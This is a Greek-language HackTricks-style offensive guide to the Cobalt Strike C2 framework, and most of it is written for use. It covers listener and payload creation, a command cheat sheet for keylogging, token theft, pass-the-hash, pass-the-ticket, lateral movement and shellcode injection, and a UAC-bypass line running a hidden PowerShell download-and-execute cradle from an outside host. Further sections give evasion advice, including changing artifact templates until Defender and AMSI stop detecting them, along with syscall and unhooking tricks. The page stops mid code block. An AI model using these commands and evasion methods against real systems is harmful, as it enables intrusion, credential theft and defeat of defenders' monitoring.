# Cobalt Strike

{{#include ../banners/hacktricks-training.md}}

### Listeners

### <span class="translation-source-anchor" id="c2-listeners"></span>Listeners C2

`Cobalt Strike -> Listeners -> Add/Edit` και στη συνέχεια μπορείτε να επιλέξετε πού θα γίνεται η ακρόαση, ποιο είδος beacon θα χρησιμοποιηθεί (http, dns, smb...) και άλλες επιλογές.

### <span class="translation-source-anchor" id="peer2peer-listeners"></span>Listeners Peer2Peer

Τα beacons αυτών των listeners δεν χρειάζεται να επικοινωνούν απευθείας με το C2· μπορούν να επικοινωνούν μαζί του μέσω άλλων beacons.

`Cobalt Strike -> Listeners -> Add/Edit` και στη συνέχεια πρέπει να επιλέξετε τα beacons TCP ή SMB

* Το **beacon TCP θα δημιουργήσει έναν listener στη θύρα που επιλέχθηκε**. Για να συνδεθείτε σε ένα beacon TCP, χρησιμοποιήστε την εντολή `connect <ip> <port>` από ένα άλλο beacon
* Το **beacon smb θα ακούει σε ένα pipename με το όνομα που επιλέχθηκε**. Για να συνδεθείτε σε ένα beacon SMB, πρέπει να χρησιμοποιήσετε την εντολή `link [target] [pipe]`.

### <span class="translation-source-anchor" id="generate--host-payloads"></span>Δημιουργία και φιλοξενία payloads

#### <span class="translation-source-anchor" id="generate-payloads-in-files"></span>Δημιουργία payloads σε αρχεία

`Attacks -> Packages ->`

* **`HTMLApplication`** για αρχεία HTA
* **`MS Office Macro`** για ένα έγγραφο office με μακροεντολή
* **`Windows Executable`** για ένα .exe, .dll ή .exe υπηρεσίας
* **`Windows Executable (S)`** για ένα **stageless** .exe, .dll ή .exe υπηρεσίας (το stageless είναι προτιμότερο από το staged, με λιγότερους δείκτες παραβίασης (IoCs))

#### <span class="translation-source-anchor" id="generate--host-payloads-1"></span>Δημιουργία και φιλοξενία payloads

`Attacks -> Web Drive-by -> Scripted Web Delivery (S)` Αυτό θα δημιουργήσει ένα script/εκτελέσιμο αρχείο για τη λήψη του beacon από το cobalt strike σε μορφές όπως: bitsadmin, exe, powershell και python

#### <span class="translation-source-anchor" id="host-payloads"></span>Φιλοξενία payloads

Αν έχετε ήδη το αρχείο που θέλετε να φιλοξενήσετε σε έναν web server, απλώς μεταβείτε στο `Attacks -> Web Drive-by -> Host File` και επιλέξτε το αρχείο που θα φιλοξενηθεί και τη διαμόρφωση του web server.

### <span class="translation-source-anchor" id="beacon-options"></span>Επιλογές beacon

<details>
<summary>Επιλογές και εντολές beacon</summary>

```bash
# Execute local .NET binary
execute-assembly </path/to/executable.exe>
# Note that to load assemblies larger than 1MB, the 'tasks_max_size' property of the malleable profile needs to be modified.

# Screenshots
printscreen    # Take a single screenshot via PrintScr method
screenshot     # Take a single screenshot
screenwatch    # Take periodic screenshots of desktop
## Go to View -> Screenshots to see them

# keylogger
keylogger [pid] [x86|x64]
## View > Keystrokes to see the keys pressed

# portscan
portscan [pid] [arch] [targets] [ports] [arp|icmp|none] [max connections] # Inject portscan action inside another process
portscan [targets] [ports] [arp|icmp|none] [max connections]

# Powershell
## Import Powershell module
powershell-import C:\path\to\PowerView.ps1
powershell-import /root/Tools/PowerSploit/Privesc/PowerUp.ps1
powershell <just write powershell cmd here> # Uses the highest supported PowerShell version (not OPSEC-friendly)
powerpick <cmdlet> <args> # This creates a sacrificial process specified by spawnto, and injects UnmanagedPowerShell into it for better opsec (not logging)
powerpick Invoke-PrivescAudit | fl
psinject <pid> <arch> <commandlet> <arguments> # This injects UnmanagedPowerShell into the specified process to run the PowerShell cmdlet.


# User impersonation
## Token generation with creds
make_token [DOMAIN\user] [password] #Create token to impersonate a user in the network
ls \\computer_name\c$ # Try to use generated token to access C$ in a computer
rev2self # Stop using token generated with make_token
## The use of make_token generates event 4624: An account was successfully logged on.  This event is very common in a Windows domain, but can be narrowed down by filtering on the Logon Type.  As mentioned above, it uses LOGON32_LOGON_NEW_CREDENTIALS which is type 9.

# UAC Bypass
elevate svc-exe <listener>
elevate uac-token-duplication <listener>
runasadmin uac-cmstplua powershell.exe -nop -w hidden -c "IEX ((new-object net.webclient).downloadstring('http://10.10.5.120:80/b'))"

## Steal token from pid
## Like make_token but stealing the token from a process
steal_token [pid] # Also, this is useful for network actions, not local actions
## From the API documentation we know that this logon type "allows the caller to clone its current token". This is why the Beacon output says Impersonated <current_username> - it's impersonating our own cloned token.
ls \\computer_name\c$ # Try to use generated token to access C$ in a computer
rev2self # Stop using token from steal_token

## Launch process with nwe credentials
spawnas [domain\username] [password] [listener] #Do it from a directory with read access like: cd C:\
## Like make_token, this will generate Windows event 4624: An account was successfully logged on but with a logon type of 2 (LOGON32_LOGON_INTERACTIVE).  It will detail the calling user (TargetUserName) and the impersonated user (TargetOutboundUserName).

## Inject into process
inject [pid] [x64|x86] [listener]
## From an OpSec point of view: Don't perform cross-platform injection unless you really have to (e.g. x86 -> x64 or x64 -> x86).

## Pass the hash
## This modification process requires patching of LSASS memory which is a high-risk action, requires local admin privileges and not all that viable if Protected Process Light (PPL) is enabled.
pth [pid] [arch] [DOMAIN\user] [NTLM hash]
pth [DOMAIN\user] [NTLM hash]

## Pass the hash through mimikatz
mimikatz sekurlsa::pth /user:<username> /domain:<DOMAIN> /ntlm:<NTLM HASH> /run:"powershell -w hidden"
## Without /run, Mimikatz spawns cmd.exe; an interactive desktop user may see the shell (SYSTEM sessions are not normally visible)
steal_token <pid> #Steal token from process created by mimikatz

## Pass the ticket
## Request a ticket
execute-assembly /root/Tools/SharpCollection/Seatbelt.exe -group=system
execute-assembly C:\path\Rubeus.exe asktgt /user:<username> /domain:<domain> /aes256:<aes_keys> /nowrap /opsec
## Create a new logon session to use with the new ticket (to not overwrite the compromised one)
make_token <domain>\<username> DummyPass
## Write the ticket on the attacker machine from a PowerShell session and load it
[System.IO.File]::WriteAllBytes("C:\Users\Administrator\Desktop\jkingTGT.kirbi", [System.Convert]::FromBase64String("[...ticket...]"))
kerberos_ticket_use C:\Users\Administrator\Desktop\jkingTGT.kirbi

## Pass the ticket from SYSTEM
## Generate a new process with the ticket
execute-assembly C:\path\Rubeus.exe asktgt /user:<USERNAME> /domain:<DOMAIN> /aes256:<AES KEY> /nowrap /opsec /createnetonly:C:\Windows\System32\cmd.exe
## Steal the token from that process
steal_token <pid>

## Extract ticket + Pass the ticket
### List tickets
execute-assembly C:\path\Rubeus.exe triage
### Dump an interesting ticket by LUID
execute-assembly C:\path\Rubeus.exe dump /service:krbtgt /luid:<luid> /nowrap
### Create new logon session, note luid and processid
execute-assembly C:\path\Rubeus.exe createnetonly /program:C:\Windows\System32\cmd.exe
### Insert ticket in generate logon session
execute-assembly C:\path\Rubeus.exe ptt /luid:0x92a8c /ticket:[...base64-ticket...]
### Finally, steal the token from that new process
steal_token <pid>

# Lateral Movement
## If a token was created it will be used
jump [method] [target] [listener]
## Methods:
## psexec                    x86   Use a service to run a Service EXE artifact
## psexec64                  x64   Use a service to run a Service EXE artifact
## psexec_psh                x86   Use a service to run a PowerShell one-liner
## winrm                     x86   Run a PowerShell script via WinRM
## winrm64                   x64   Run a PowerShell script via WinRM
## wmi_msbuild               x64   WMI lateral movement with an MSBuild inline C# task (OPSEC)


remote-exec [method] [target] [command] # remote-exec doesn't return output
## Methods:
## psexec                          Remote execute via Service Control Manager
## winrm                           Remote execute via WinRM (PowerShell)
## wmi                             Remote execute via WMI

## To execute a beacon with wmi (it isn't in the jump command) just upload the beacon and execute it
beacon> upload C:\Payloads\beacon-smb.exe
beacon> remote-exec wmi srv-1 C:\Windows\beacon-smb.exe


# Pass session to Metasploit - Through listener
## On the Metasploit host
msf6 > use exploit/multi/handler
msf6 exploit(multi/handler) > set payload windows/meterpreter/reverse_http
msf6 exploit(multi/handler) > set LHOST eth0
msf6 exploit(multi/handler) > set LPORT 8080
msf6 exploit(multi/handler) > exploit -j

## On cobalt: Listeners > Add and set the Payload to Foreign HTTP. Set the Host to 10.10.5.120, the Port to 8080 and click Save.
beacon> spawn metasploit
## You can only spawn x86 Meterpreter sessions with the foreign listener.

# Pass session to Metasploit - Through shellcode injection
## On metasploit host
msfvenom -p windows/x64/meterpreter_reverse_http LHOST=<IP> LPORT=<PORT> -f raw -o /tmp/msf.bin
## Run msfvenom and prepare the multi/handler listener

## Copy bin file to cobalt strike host
ps
shinject <pid> x64 C:\Payloads\msf.bin #Inject metasploit shellcode in a x64 process

# Pass metasploit session to cobalt strike
## Generate stageless Beacon shellcode: go to Attacks > Packages > Windows Executable (S), select the listener, choose Raw output, and enable the x64 payload.
## Use post/windows/manage/shellcode_inject in metasploit to inject the generated cobalt srike shellcode


# Pivoting
## Open a socks proxy in the teamserver
beacon> socks 1080

# SSH connection
beacon> ssh 10.10.17.12:22 username password
```

</details>

### <span class="translation-source-anchor" id="custom-implants--linux-beacons"></span>Προσαρμοσμένα implants / Linux Beacons

- Ένας προσαρμοσμένος agent χρειάζεται μόνο να επικοινωνεί μέσω του πρωτοκόλλου HTTP/S του Cobalt Strike Team Server (προεπιλεγμένο malleable C2 profile), ώστε να εγγράφεται, να πραγματοποιεί check-in και να λαμβάνει εργασίες. Υλοποιήστε τα ίδια URI, headers και μηχανισμό κρυπτογράφησης metadata που ορίζονται στο profile, ώστε να επαναχρησιμοποιείτε το UI του Cobalt Strike για την ανάθεση εργασιών και την προβολή των αποτελεσμάτων.<sup>[[1]](#references)[[4]](#references)[[5]](#references)[[6]](#references)[[7]](#references)</sup>
- Ένα Aggressor Script (π.χ. `CustomBeacon.cna`) μπορεί να περιλαμβάνει τη δημιουργία payload για το beacon που δεν εκτελείται σε Windows, ώστε οι χειριστές να επιλέγουν τον listener και να δημιουργούν payloads ELF απευθείας από το GUI.
- Παραδείγματα handlers εργασιών Linux που εκτίθενται στον Team Server: `sleep`, `cd`, `pwd`, `shell` (εκτέλεση αυθαίρετων εντολών), `ls`, `upload`, `download` και `exit`. Αυτά αντιστοιχούν στα task IDs που αναμένει ο Team Server και πρέπει να υλοποιηθούν στην πλευρά του server, ώστε να επιστρέφουν αποτελέσματα στη σωστή μορφή.
- Η υποστήριξη BOF σε Linux μπορεί να προστεθεί με τη φόρτωση Beacon Object Files μέσα στην ίδια διεργασία μέσω του [ELFLoader της TrustedSec](https://github.com/trustedsec/ELFLoader) (υποστηρίζει επίσης BOFs τύπου Outflank), επιτρέποντας σε αρθρωτές λειτουργίες μετά την εκμετάλλευση να εκτελούνται στο πλαίσιο και με τα προνόμια του implant, χωρίς να δημιουργούνται νέες διεργασίες.<sup>[[2]](#references)[[3]](#references)</sup>
  Για επισημάνσεις σχετικά με τις μορφές loader στο Linux και τα όρια των διεργασιών, μαζί με ένα ξεχωριστό παράδειγμα ανάθεσης εργασιών BOF, δείτε το [Μορφές BOF loader και όρια διεργασιών στο Linux](../linux-hardening/post-exploitation/linux-fileless-execution.md#linux-bof-loader-formats-and-process-boundaries).
- Ενσωματώστε έναν SOCKS handler στο προσαρμοσμένο beacon, ώστε οι δυνατότητες pivoting να είναι αντίστοιχες με εκείνες των Windows Beacons: όταν ο χειριστής εκτελεί το `socks <port>`, το implant πρέπει να ανοίγει έναν τοπικό proxy για να δρομολογεί τα εργαλεία του χειριστή μέσω του παραβιασμένου Linux host προς τα εσωτερικά δίκτυα.

## Opsec

### Execute-Assembly

Το **`execute-assembly`** χρησιμοποιεί μια **αναλώσιμη διεργασία** και εκτελεί το καθορισμένο πρόγραμμα μέσω έγχυσης σε απομακρυσμένη διεργασία. Αυτό γίνεται πολύ εύκολα αντιληπτό, καθώς η έγχυση σε μια διεργασία χρησιμοποιεί ορισμένα Win APIs που παρακολουθεί κάθε EDR. Ωστόσο, υπάρχουν ορισμένα προσαρμοσμένα εργαλεία που μπορούν να χρησιμοποιηθούν για τη φόρτωση κώδικα στην ίδια διεργασία:

- [https://github.com/anthemtotheego/InlineExecute-Assembly](https://github.com/anthemtotheego/InlineExecute-Assembly)
- [https://github.com/kyleavery/inject-assembly](https://github.com/kyleavery/inject-assembly)
- Στο Cobalt Strike μπορείτε επίσης να χρησιμοποιήσετε BOF (Beacon Object Files): [https://github.com/CCob/BOF.NET](https://github.com/CCob/BOF.NET)

Το Aggressor Script `https://github.com/outflanknl/HelpColor` θα δημιουργήσει την εντολή `helpx` στο Cobalt Strike, η οποία θα χρωματίζει τις εντολές ανάλογα με το αν είναι BOFs (πράσινο), Frok&Run (κίτρινο) ή παρόμοιες, ή αν είναι ProcessExecution, έγχυση ή παρόμοιες (κόκκινο). Αυτό βοηθά να γνωρίζετε ποιες εντολές είναι πιο διακριτικές.

### <span class="translation-source-anchor" id="modern-in-process-post-execution"></span>Σύγχρονη εκτέλεση λειτουργιών μετά την εκμετάλλευση μέσα στην ίδια διεργασία

Οι πρόσφατες εκδόσεις προσθέτουν δύο εναλλακτικές όταν ένα κλασικό COFF BOF είναι υπερβολικά περιοριστικό:

- Το **Beacon Interpreter** μεταγλωττίζει κώδικα C στον Team Server σε ενδιάμεσο bytecode και τον εκτελεί σε μια VM ενσωματωμένη στο Beacon. Το bytecode παραμένει δεδομένα αντί για εγγενή εκτελέσιμο κώδικα, αποφεύγοντας έτσι την πρόσθετη δέσμευση εκτελέσιμης μνήμης και τη μετάβαση δικαιωμάτων από RW σε RX που απαιτούνται συνήθως για τη φόρτωση ενός BOF. Τα scripts μπορούν να εισάγουν το Beacon API και να δηλώνουν πρωτότυπα Dynamic Function Resolution (DFR) όπως στα BOF.
- Το **BOF-PE** φορτώνει ένα πλήρες EXE ή DLL στο τρέχον Beacon. Αυτή η μορφή υποστηρίζει κανονικά PE imports, χειρισμό εξαιρέσεων, πιο σύνθετη C++ και εξωτερικές βιβλιοθήκες, διατηρώντας παράλληλα το Beacon API. Είναι πιο βαρύ από ένα μικρό COFF BOF, οπότε επιλέξτε το μόνο όταν είναι χρήσιμες οι πρόσθετες δυνατότητες του περιβάλλοντος εκτέλεσης.

```bash
# Compile a C script on the Team Server and execute its bytecode
beacon-interpreter /path/to/script.c

# Execute a BOF-PE in the current Beacon
inline-execute-pe /path/to/tool.x64.exe
```

Αυτοί οι μηχανισμοί μειώνουν τα σήματα που σχετίζονται με τον loader, όχι την τηλεμετρία που παράγουν οι ενέργειες του script ή οι κλήσεις στο Windows API.<sup>[[8]](#references)</sup>

### <span class="translation-source-anchor" id="act-as-the-user"></span>Ενεργήστε ως ο χρήστης

Θα μπορούσατε να ελέγξετε συμβάντα όπως τα `Seatbelt.exe LogonEvents ExplicitLogonEvents PoweredOnEvents`: 

- Security EID 4624 - Ελέγξτε όλες τις διαδραστικές συνδέσεις για να μάθετε τις συνήθεις ώρες λειτουργίας.
- System EID 12,13 - Ελέγξτε τη συχνότητα τερματισμού, εκκίνησης και αναστολής λειτουργίας.
- Security EID 4624/4625 - Ελέγξτε τις εισερχόμενες έγκυρες και μη έγκυρες προσπάθειες NTLM.
- Security EID 4648 - Αυτό το συμβάν δημιουργείται όταν χρησιμοποιούνται διαπιστευτήρια σε απλό κείμενο για σύνδεση. Αν το δημιούργησε μια διεργασία, το εκτελέσιμο αρχείο ενδέχεται να περιέχει τα διαπιστευτήρια σε απλό κείμενο, σε αρχείο ρυθμίσεων ή μέσα στον κώδικα.

Όταν χρησιμοποιείτε το `jump` από το cobalt strike, είναι προτιμότερο να χρησιμοποιείτε τη μέθοδο `wmi_msbuild` ώστε η νέα διεργασία να φαίνεται πιο νόμιμη.

### <span class="translation-source-anchor" id="use-computer-accounts"></span>Χρησιμοποιήστε λογαριασμούς υπολογιστών

Είναι σύνηθες οι αμυνόμενοι να ελέγχουν ασυνήθιστες συμπεριφορές που προέρχονται από χρήστες και **να εξαιρούν από την παρακολούθησή τους λογαριασμούς υπηρεσιών και λογαριασμούς υπολογιστών όπως ο `*$`**. Θα μπορούσατε να χρησιμοποιήσετε αυτούς τους λογαριασμούς για πλευρική μετακίνηση ή κλιμάκωση προνομίων.

### <span class="translation-source-anchor" id="use-stageless-payloads"></span>Χρησιμοποιήστε stageless payloads

Τα stageless payloads προκαλούν λιγότερα ανιχνεύσιμα συμβάντα από τα staged, επειδή δεν χρειάζεται να κατεβάσουν ένα δεύτερο στάδιο από τον C2 server. Αυτό σημαίνει ότι δεν δημιουργούν κίνηση δικτύου μετά την αρχική σύνδεση, οπότε είναι λιγότερο πιθανό να εντοπιστούν από άμυνες που βασίζονται στο δίκτυο.

### Tokens & Token Store

Να είστε προσεκτικοί όταν υποκλέπτετε ή δημιουργείτε tokens, επειδή ένα EDR μπορεί να απαριθμήσει τα tokens των threads και να εντοπίσει μέσα στη διεργασία ένα **token που ανήκει σε διαφορετικό χρήστη** ή ακόμη και στο SYSTEM.

Αυτό επιτρέπει την αποθήκευση tokens **ανά beacon**, ώστε να μη χρειάζεται να υποκλέπτετε ξανά και ξανά το ίδιο token. Είναι χρήσιμο για πλευρική μετακίνηση ή όταν χρειάζεται να χρησιμοποιήσετε ένα υποκλεμμένο token πολλές φορές:

- `token-store steal <pid>`
- `token-store steal-and-use <pid>`
- token-store show
- `token-store use <id>`
- `token-store remove <id>`
- token-store remove-all

Κατά την πλευρική μετακίνηση, συνήθως είναι προτιμότερο **να υποκλέψετε ένα token παρά να δημιουργήσετε νέο** ή να πραγματοποιήσετε επίθεση pass the hash.

### Guardrails

Το Cobalt Strike διαθέτει μια λειτουργία που ονομάζεται **Guardrails** και βοηθά στην αποτροπή της χρήσης ορισμένων εντολών ή ενεργειών που θα μπορούσαν να εντοπιστούν από τους αμυνόμενους. Τα Guardrails μπορούν να ρυθμιστούν ώστε να αποκλείουν συγκεκριμένες εντολές, όπως οι `make_token`, `jump`, `remote-exec` και άλλες που χρησιμοποιούνται συχνά για πλευρική μετακίνηση ή κλιμάκωση προνομίων.

Επιπλέον, το αποθετήριο [https://github.com/Arvanaghi/CheckPlease/wiki/System-Related-Checks](https://github.com/Arvanaghi/CheckPlease/wiki/System-Related-Checks) περιέχει επίσης ορισμένους ελέγχους και ιδέες που θα μπορούσατε να λάβετε υπόψη πριν εκτελέσετε ένα payload.

### <span class="translation-source-anchor" id="tickets-encryption"></span>Κρυπτογράφηση tickets

Σε ένα AD, προσέξτε την κρυπτογράφηση των tickets. Από προεπιλογή, ορισμένα εργαλεία χρησιμοποιούν κρυπτογράφηση RC4 για τα Kerberos tickets, η οποία είναι λιγότερο ασφαλής από την κρυπτογράφηση AES, ενώ τα ενημερωμένα περιβάλλοντα χρησιμοποιούν εξ ορισμού AES. Αυτό μπορεί να εντοπιστεί από αμυνόμενους που παρακολουθούν τη χρήση αδύναμων αλγορίθμων κρυπτογράφησης.

### <span class="translation-source-anchor" id="avoid-defaults"></span>Αποφύγετε τις προεπιλεγμένες ρυθμίσεις

Όταν χρησιμοποιείτε το Cobalt Stricke, τα SMB pipes έχουν εξ ορισμού τα ονόματα `msagent_####` και `"status_####`. Αλλάξτε αυτά τα ονόματα. Μπορείτε να ελέγξετε τα ονόματα των υπαρχόντων pipes από το Cobal Strike με την εντολή: `ls \\.\pipe\`

Επιπλέον, στις SSH sessions δημιουργείται ένα pipe με όνομα `\\.\pipe\postex_ssh_####`. Αλλάξτε το με το `set ssh_pipename "<new_name>";`.

Επίσης, σε επιθέσεις post-exploitation, τα pipes `\\.\pipe\postex_####` μπορούν να τροποποιηθούν με το `set pipename "<new_name>"`.

Στα profiles του Cobalt Strike μπορείτε επίσης να τροποποιήσετε στοιχεία όπως:

- Η αποφυγή της χρήσης του `rwx`
- Ο τρόπος λειτουργίας του process injection (ποια APIs θα χρησιμοποιηθούν) στο block `process-inject {...}`
- Ο τρόπος λειτουργίας του «fork and run» στο block `post-ex {…}`
- Ο χρόνος sleep
- Το μέγιστο μέγεθος των εκτελέσιμων αρχείων που θα φορτωθούν στη μνήμη
- Το αποτύπωμα στη μνήμη και το περιεχόμενο των DLL με το block `stage {...}`
- Η κίνηση δικτύου

### <span class="translation-source-anchor" id="sleepmask-and-beacongate"></span>Sleepmask και BeaconGate

Ένα Sleepmask μετασχηματίζει το Beacon και τις κατανομές heap που παρακολουθεί όσο αυτό είναι αδρανές και, στη συνέχεια, τα επαναφέρει για την εκτέλεση εργασιών. Οι τρέχουσες εκδόσεις παρέχουν μια προεπιλεγμένη υλοποίηση που δυσχεραίνει τον εντοπισμό, αλλά τα προσαρμοσμένα Sleepmask BOFs παραμένουν χρήσιμα όταν διαφέρουν οι απαιτήσεις για τη διάταξη μνήμης, τις κατανομές ή το call stack. Από την έκδοση 4.13, το προεπιλεγμένο Sleepmask πλαστογραφεί επίσης τη διεύθυνση επιστροφής για APIs των οποίων οι κλήσεις διεκπεραιώνονται μέσω του BeaconGate.<sup>[[8]](#references)</sup>

Το **BeaconGate** επεκτείνει αυτόν τον σχεδιασμό πέρα από το `Sleep`: επιλεγμένες κλήσεις WinAPI αναπαρίστανται ως δομές `FUNCTION_CALL` και προωθούνται στο Sleepmask BOF, το οποίο μπορεί να αποκρύψει το Beacon κατά την εκτέλεση της κλήσης. Το profile μπορεί να εφαρμόσει το gate σε μια ομάδα (`Comms`, `Core`, `Cleanup` ή `All`) ή μόνο σε μεμονωμένα APIs:<sup>[[9]](#references)</sup>

```text
stage {
    set sleep_mask "true";
    set syscall_method "Indirect";

    beacon_gate {
        VirtualAlloc;       # Routed through BeaconGate
        VirtualAllocEx;
        InternetConnectA;
    }
}
```

Για ένα API που αναφέρεται στο `beacon_gate`, η πύλη έχει προτεραιότητα έναντι του `syscall_method`· τα API που δεν αναφέρονται εκεί μπορούν και πάλι να χρησιμοποιούν τη ρυθμισμένη μέθοδο syscall. Τα `beacon_gate disable` και `beacon_gate enable` ενεργοποιούν και απενεργοποιούν τη λειτουργία κατά την εκτέλεση. Μην ενεργοποιείτε το `All` χωρίς έλεγχο: εντολές όπως η `ps` καλούν επανειλημμένα τα `OpenProcess`/`CloseHandle` και μπορούν να προκαλέσουν απότομη αύξηση της χρήσης CPU όταν κάθε κλήση αποκρύπτει και επαναφέρει το Beacon. Το Sleepmask-VS παρέχει προσομοιωμένη κατάσταση Beacon/Sleepmask για τον εντοπισμό σφαλμάτων σε προσαρμοσμένες πύλες, χωρίς να χρειάζεται να τις δοκιμάζετε επανειλημμένα μέσω ενός ενεργού implant.<sup>[[9]](#references)</sup>

### <span class="translation-source-anchor" id="noisy-proc-injections"></span>Θορυβώδεις εγχύσεις σε διεργασίες

Η έγχυση κώδικα σε μια διεργασία είναι συνήθως πολύ θορυβώδης, επειδή **καμία συνηθισμένη διεργασία δεν εκτελεί συνήθως αυτή την ενέργεια και επειδή οι τρόποι για να γίνει αυτό είναι πολύ περιορισμένοι**. Επομένως, μπορεί να εντοπιστεί από συστήματα ανίχνευσης βάσει συμπεριφοράς. Επιπλέον, μπορεί να εντοπιστεί και από EDR που σαρώνουν το δίκτυο για **νήματα που περιέχουν κώδικα ο οποίος δεν υπάρχει στον δίσκο** (αν και αυτό είναι σύνηθες σε διεργασίες όπως οι browsers που χρησιμοποιούν JIT). Παράδειγμα: [https://gist.github.com/jaredcatkinson/23905d34537ce4b5b1818c3e6405c1d2](https://gist.github.com/jaredcatkinson/23905d34537ce4b5b1818c3e6405c1d2)

### <span class="translation-source-anchor" id="spawnas--pid-and-ppid-relationships"></span>Spawnas | Σχέσεις PID και PPID

Κατά τη δημιουργία μιας νέας διεργασίας, είναι σημαντικό να **διατηρείται μια φυσιολογική σχέση γονέα-παιδιού** μεταξύ των διεργασιών, ώστε να αποφεύγεται ο εντοπισμός. Αν το svchost.exec εκτελεί το iexplorer.exe, αυτό θα φανεί ύποπτο, καθώς το svchost.exe δεν είναι γονική διεργασία του iexplorer.exe σε ένα κανονικό περιβάλλον Windows.

Όταν δημιουργείται ένα νέο beacon στο Cobalt Strike, από προεπιλογή δημιουργείται μια διεργασία που χρησιμοποιεί **`rundll32.exe`** για να εκτελέσει τον νέο listener. Αυτό δεν είναι ιδιαίτερα δυσδιάκριτο και μπορεί να εντοπιστεί εύκολα από EDR. Επιπλέον, το `rundll32.exe` εκτελείται χωρίς ορίσματα, γεγονός που το καθιστά ακόμη πιο ύποπτο.

Με την ακόλουθη εντολή του Cobalt Strike, μπορείτε να ορίσετε μια διαφορετική διεργασία για τη δημιουργία του νέου beacon, ώστε να είναι λιγότερο εύκολο να εντοπιστεί:

```bash
spawnto x86 svchost.exe
```

Μπορείτε επίσης να αλλάξετε τις ρυθμίσεις **`spawnto_x86` και `spawnto_x64`** σε ένα προφίλ.

### <span class="translation-source-anchor" id="proxying-attackers-traffic"></span>Δρομολόγηση της κίνησης των επιτιθέμενων μέσω proxy

Οι επιτιθέμενοι μερικές φορές χρειάζεται να μπορούν να εκτελούν εργαλεία τοπικά, ακόμη και σε μηχανήματα Linux, και να κατευθύνουν την κίνηση των θυμάτων προς το εργαλείο (π.χ. για NTLM relay).

Επιπλέον, μερικές φορές, για μια επίθεση pass-the-hash ή pass-the-ticket, είναι πιο διακριτικό για τον επιτιθέμενο να **προσθέσει αυτό το hash ή ticket στη δική του διεργασία LSASS** τοπικά και έπειτα να χρησιμοποιήσει αυτή τη διεργασία ως ενδιάμεσο σημείο, αντί να τροποποιήσει μια διεργασία LSASS στον υπολογιστή ενός θύματος.

Ωστόσο, πρέπει να είστε **προσεκτικοί με την κίνηση που παράγεται**, καθώς μπορεί να στέλνετε ασυνήθιστη κίνηση (Kerberos;) από τη διεργασία του backdoor σας. Για να το αποφύγετε, θα μπορούσατε να χρησιμοποιήσετε μια διεργασία browser ως ενδιάμεσο σημείο (αν και η έγχυση σε μια διεργασία μπορεί να σας προδώσει, οπότε σκεφτείτε έναν διακριτικό τρόπο να το κάνετε).


### <span class="translation-source-anchor" id="avoiding-avs"></span>Αποφυγή συστημάτων AV

#### <span class="translation-source-anchor" id="avamsietw-bypass"></span>Παράκαμψη AV/AMSI/ETW

Δείτε τη σελίδα:


{{#ref}}
av-bypass.md
{{#endref}}


#### Artifact Kit

Συνήθως στο `/opt/cobaltstrike/artifact-kit` μπορείτε να βρείτε τον κώδικα και τα προμεταγλωττισμένα πρότυπα (στο `/src-common`) των payloads που πρόκειται να χρησιμοποιήσει το Cobalt Strike για να δημιουργήσει τα δυαδικά beacons.

Χρησιμοποιώντας το [ThreatCheck](https://github.com/rasta-mouse/ThreatCheck) με το backdoor που δημιουργήθηκε (ή απλώς με το μεταγλωττισμένο πρότυπο), μπορείτε να εντοπίσετε τι ενεργοποιεί το Defender. Συνήθως πρόκειται για μια συμβολοσειρά. Επομένως, μπορείτε απλώς να τροποποιήσετε τον κώδικα που δημιουργεί το backdoor, ώστε αυτή η συμβολοσειρά να μην εμφανίζεται στο τελικό δυαδικό αρχείο.

Αφού τροποποιήσετε τον κώδικα, απλώς εκτελέστε το `./build.sh` από τον ίδιο κατάλογο και αντιγράψτε τον φάκελο `dist-pipe/` στον Windows client, στη θέση `C:\Tools\cobaltstrike\ArtifactKit`.

```
pscp -r root@kali:/opt/cobaltstrike/artifact-kit/dist-pipe .
```

Μην ξεχάσετε να φορτώσετε το επιθετικό script `dist-pipe\artifact.cna` ώστε να υποδείξετε στο Cobalt Strike να χρησιμοποιήσει τους πόρους από τον δίσκο που θέλουμε και όχι εκείνους που έχουν ήδη φορτωθεί.

#### Resource Kit

Ο φάκελος ResourceKit περιέχει τα πρότυπα για τα payloads του Cobalt Strike που βασίζονται σε script, συμπεριλαμβανομένων των PowerShell, VBA και HTA.

Χρησιμοποιώντας το [ThreatCheck](https://github.com/rasta-mouse/ThreatCheck) με τα πρότυπα, μπορείτε να εντοπίσετε τι δεν αρέσει στο defender (στο AMSI, στην προκειμένη περίπτωση) και να το τροποποιήσετε:

```
.\ThreatCheck.exe -e AMSI -f .\cobaltstrike\ResourceKit\template.x64.ps1
```

Τροποποιώντας τις γραμμές που ανιχνεύονται, μπορεί κανείς να δημιουργήσει ένα πρότυπο που δεν θα εντοπίζεται.

Μην ξεχάσετε να φορτώσετε το aggressive script `ResourceKit\resources.cna`, ώστε το Cobalt Strike να χρησιμοποιεί τους πόρους από τον δίσκο που θέλουμε και όχι εκείνους που έχουν φορτωθεί.

#### Function hooks | Syscall

Το function hooking είναι μια πολύ συνηθισμένη μέθοδος που χρησιμοποιούν τα ERD για να ανιχνεύουν κακόβουλη δραστηριότητα. Το Cobalt Strike σάς επιτρέπει να παρακάμψετε αυτά τα hooks χρησιμοποιώντας **syscalls** αντί για τις τυπικές κλήσεις του Windows API, μέσω της ρύθμισης **`None`**, ή να χρησιμοποιήσετε την έκδοση `Nt*` μιας συνάρτησης με τη ρύθμιση **`Direct`**, ή απλώς να παρακάμψετε τη συνάρτηση `Nt*` με την επιλογή **`Indirect`** στο malleable profile. Ανάλογα με το σύστημα, μία επιλογή μπορεί να είναι πιο δυσδιάκριτη από την άλλη.

Αυτό μπορεί να οριστεί στο profile ή με τη χρήση της εντολής **`syscall-method`**

 Ωστόσο, αυτό θα μπορούσε επίσης να προκαλέσει θόρυβο.

Μια επιλογή που παρέχει το Cobalt Strike για την παράκαμψη των function hooks είναι η αφαίρεσή τους με το [**unhook-bof**](https://github.com/Cobalt-Strike/unhook-bof).

Θα μπορούσατε επίσης να ελέγξετε ποιες συναρτήσεις έχουν hooks με το [**https://github.com/Mr-Un1k0d3r/EDRs**](https://github.com/Mr-Un1k0d3r/EDRs) ή το [**https://github.com/matterpreter/OffensiveCSharp/tree/master/HookDetector**](https://github.com/matterpreter/OffensiveCSharp/tree/master/HookDetector)




<details>
<summary>Διάφορες εντολές του Cobalt Strike</summary>

```bash
cd C:\Tools\neo4j\bin
neo4j.bat console
http://localhost:7474/ --> Change password
execute-assembly C:\Tools\SharpHound3\SharpHound3\bin\Debug\SharpHound.exe -c All -d DOMAIN.LOCAL



# Change powershell
C:\Tools\cobaltstrike\ResourceKit
template.x64.ps1
# Change $var_code -> $polop
# $x --> $ar
